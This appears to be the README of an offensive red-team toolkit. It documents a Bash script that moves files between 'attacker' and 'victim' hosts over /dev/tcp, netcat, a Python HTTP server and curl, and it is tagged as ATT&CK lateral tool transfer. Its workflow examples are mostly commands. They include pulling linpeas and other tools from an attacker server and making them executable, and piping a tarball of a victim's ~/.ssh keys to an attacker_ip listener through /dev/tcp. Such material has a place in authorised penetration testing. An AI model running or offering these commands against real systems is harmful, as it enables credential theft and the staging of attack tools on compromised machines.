# lateral/

File transfer between hosts using Bash-native channels and tools commonly present on minimal Linux installs.

---

## Scripts

### `tcp_transfer.sh` — File transfer via /dev/tcp, nc, and curl

**ATT&CK:** T1570 — Lateral Tool Transfer

Four modes covering the most common lateral transfer scenarios. Each mode has different dependency requirements — the script reports clearly if a required tool is missing.

```
Mode       Sender needs          Receiver needs
---------  --------------------  ---------------------------
send       bash /dev/tcp         nc listener (recv mode)
recv       —                     nc
serve      python3               curl (fetch mode)
fetch      curl                  python3 http.server (serve mode)
```

---

#### `send` — Push a file via /dev/tcp

The sender reads the file and redirects it into Bash's `/dev/tcp/` pseudo-device. The receiver must have a listener open before the sender runs.

```bash
# 1. On receiver (listen first)
bash tcp_transfer.sh recv 4444 /tmp/payload.sh

# 2. On sender
bash tcp_transfer.sh send /tmp/payload.sh 192.168.56.20 4444
```

The receiver side (`recv` mode) uses `nc -lvnp`. If nc is not available on the receiver, use the `serve/fetch` workflow instead.

**How it works:**
```bash
cat "$file" > /dev/tcp/$host/$port
```
Opening `/dev/tcp/host/port` for writing causes Bash to establish a TCP connection and write the file's bytes directly. Zero additional tools on the sender.

---

#### `serve` — Serve files over HTTP

Starts a temporary HTTP server in the target directory using `python3 -m http.server`. The receiving host pulls the file with `curl` or any HTTP client.

```bash
# On attacker — serve a directory
bash tcp_transfer.sh serve /tmp/tools 8080

# On victim — pull the file (fully native with curl)
bash tcp_transfer.sh fetch http://192.168.56.10:8080/linpeas.sh /tmp/linpeas.sh
```

Serving a single file changes into that file's directory automatically, so the URL is `http://host:port/filename`.

---

#### `fetch` — Pull a file via curl

The simplest mode — just a curl wrapper with clean output. Useful when the source is any HTTP server (attacker's machine, S3 pre-signed URL, GitHub releases, etc.).

```bash
bash tcp_transfer.sh fetch http://192.168.56.10:8080/tool.sh /tmp/tool.sh
bash tcp_transfer.sh fetch https://github.com/.../releases/download/v1/tool /tmp/tool
```

---

## Workflow examples

**Scenario 1 — Restricted pivot (no nc on victim, bash + curl available):**
```bash
# Attacker serves tools
bash tcp_transfer.sh serve /opt/tools 8080

# Victim pulls
bash tcp_transfer.sh fetch http://attacker:8080/scan.sh /tmp/scan.sh
chmod +x /tmp/scan.sh
```

**Scenario 2 — Exfiltrate a file back to attacker (nc available):**
```bash
# Attacker listens
bash tcp_transfer.sh recv 4444 /tmp/loot.tar.gz

# Victim sends
tar czf - /home/user/.ssh | bash -c 'cat > /dev/tcp/attacker_ip/4444'
```

**Scenario 3 — Machine A to Machine B with only /dev/tcp + nc:**
```bash
# Machine B — listen
nc -lvnp 9001 > /tmp/received.sh

# Machine A — send
bash tcp_transfer.sh send /tmp/scan.sh 192.168.56.200 9001
```
